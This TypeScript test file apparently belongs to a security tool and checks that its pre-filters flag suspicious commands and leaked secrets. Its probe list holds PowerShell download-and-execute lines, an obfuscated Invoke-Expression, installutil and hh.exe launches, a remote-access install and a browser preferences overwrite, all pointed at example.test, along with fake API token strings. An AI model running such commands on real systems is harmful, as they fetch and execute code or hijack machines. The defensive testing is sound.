// Copyright 2026 The SafetyCatch Authors
// SPDX-License-Identifier: Apache-2.0
//
// 0.11.0: third-audit fixes. The cheap pre-filters in the page must never drop text that the engine rates medium or
// higher, so every probe below goes through both. All samples are harmless: reserved host names, fake tokens built
// at run time from pieces, nothing is fetched or run.

import assert from 'node:assert/strict';
import { test } from 'node:test';
import { analyzeCommand, scanSecrets } from 'safetycatch-engine';
import { mightHoldSecret, needsCommandCheck } from '../src/shared/prefilter.ts';

const j = (...parts: string[]): string => parts.join('');
const WC = j('(New-Object Net.Web', 'Client)');
const rank = { safe: 0, low: 1, medium: 2, high: 3, critical: 4 } as const;

const COMMANDS: readonly string[] = [
  `${WC}.${j('Download', 'File')}('https://example.test/x.exe','x.exe')\nstart x.exe`,
  `${WC}.${j('Download', 'File')}('https://example.test/x.exe','x.exe')\n& .\\x.exe`,
  `& (gcm *ke-E*) ${WC}.${j('Download', 'String')}('https://example.test/a')`,
  `${j('Start-Bits', 'Transfer')} https://example.test/x.exe\nstart x.exe`,
  j('h', 'h https://example.test/help.chm'),
  j('copy x.json "Secure ', 'Preferences"'),
  j('winget install Any', 'Desk.AnyDesk'),
  j('install', 'util https://example.test/a.dll'),
  `[System.Net.Http.HttpClient]::new().GetStringAsync('https://example.test/a').Result`,
  j('powershell ', '–', 'Command "start x.exe"'),
];

test('every command the engine rates medium or higher reaches it from a copy', () => {
  let checked = 0;
  for (const text of COMMANDS) {
    const level = analyzeCommand(text).level;
    if (rank[level] < rank.medium) continue;
    checked++;
    assert.equal(needsCommandCheck(text), true, `${level}: ${text}`);
  }
  assert.ok(checked >= 6, `only ${checked} probes were rated medium or higher by the engine`);
});

test('ordinary prose and short notes still skip the engine', () => {
  for (const text of [
    'Thanks for the update, see you on Monday at the office.',
    'Please start the meeting without me... I will join later.',
    '... and that is how the story ended.',
    'The ending was great & the music too.',
    'https://example.test/some/page',
  ]) {
    assert.equal(needsCommandCheck(text), false, text);
  }
});

const SECRETS: readonly string[] = [
  `curl https://api.example.test/v1 -H "Authorization: ${j('Bea', 'rer')} ${'Ab3dE6gH9jK2mN5pQ8sT1vW4yZ7bC0'}"`,
  j('https://hooks.', 'slack.com/services/', 'T00000000/B00000000/', 'XXXXXXXXXXXXXXXXXXXXXXXX'),
  j('ya', '29.', 'a0AfH6SMBx', 'Q1w2E3r4T5y6U7i8O9p0'),
  j('GOC', 'SPX-', 'Ab1Cd2Ef3Gh4Ij5Kl6Mn7Op8Qr9'),
  j('wh', 'sec_', 'MfKQ9r8GKYqrTwjUPD8ILPZIo2LaLaSw'),
  j('gl', 'dt-', 'Zx9Yw8Vu7Ts6Rq5Po4Nm'),
  j('xa', 'pp-1-', 'A0123456789-1234567890123-', 'abcdef0123456789abcdef0123456789abcdef0123456789abcdef0123456789'),
  j('xo', 'xo-', '1234567890-1234567890-abcdefghijABCDEFGHIJ'),
  j('AB', 'IA', 'ZZZZZZZZZZZZ'),
];

test('every secret the engine rates medium or higher reaches it from an AI-chat paste', () => {
  let checked = 0;
  for (const text of SECRETS) {
    const level = scanSecrets(text).level;
    if (rank[level] < rank.medium) continue;
    checked++;
    assert.equal(mightHoldSecret(text), true, `${level}: ${text.slice(0, 40)}`);
  }
  assert.ok(checked >= 5, `only ${checked} secret probes were rated medium or higher by the engine`);
});
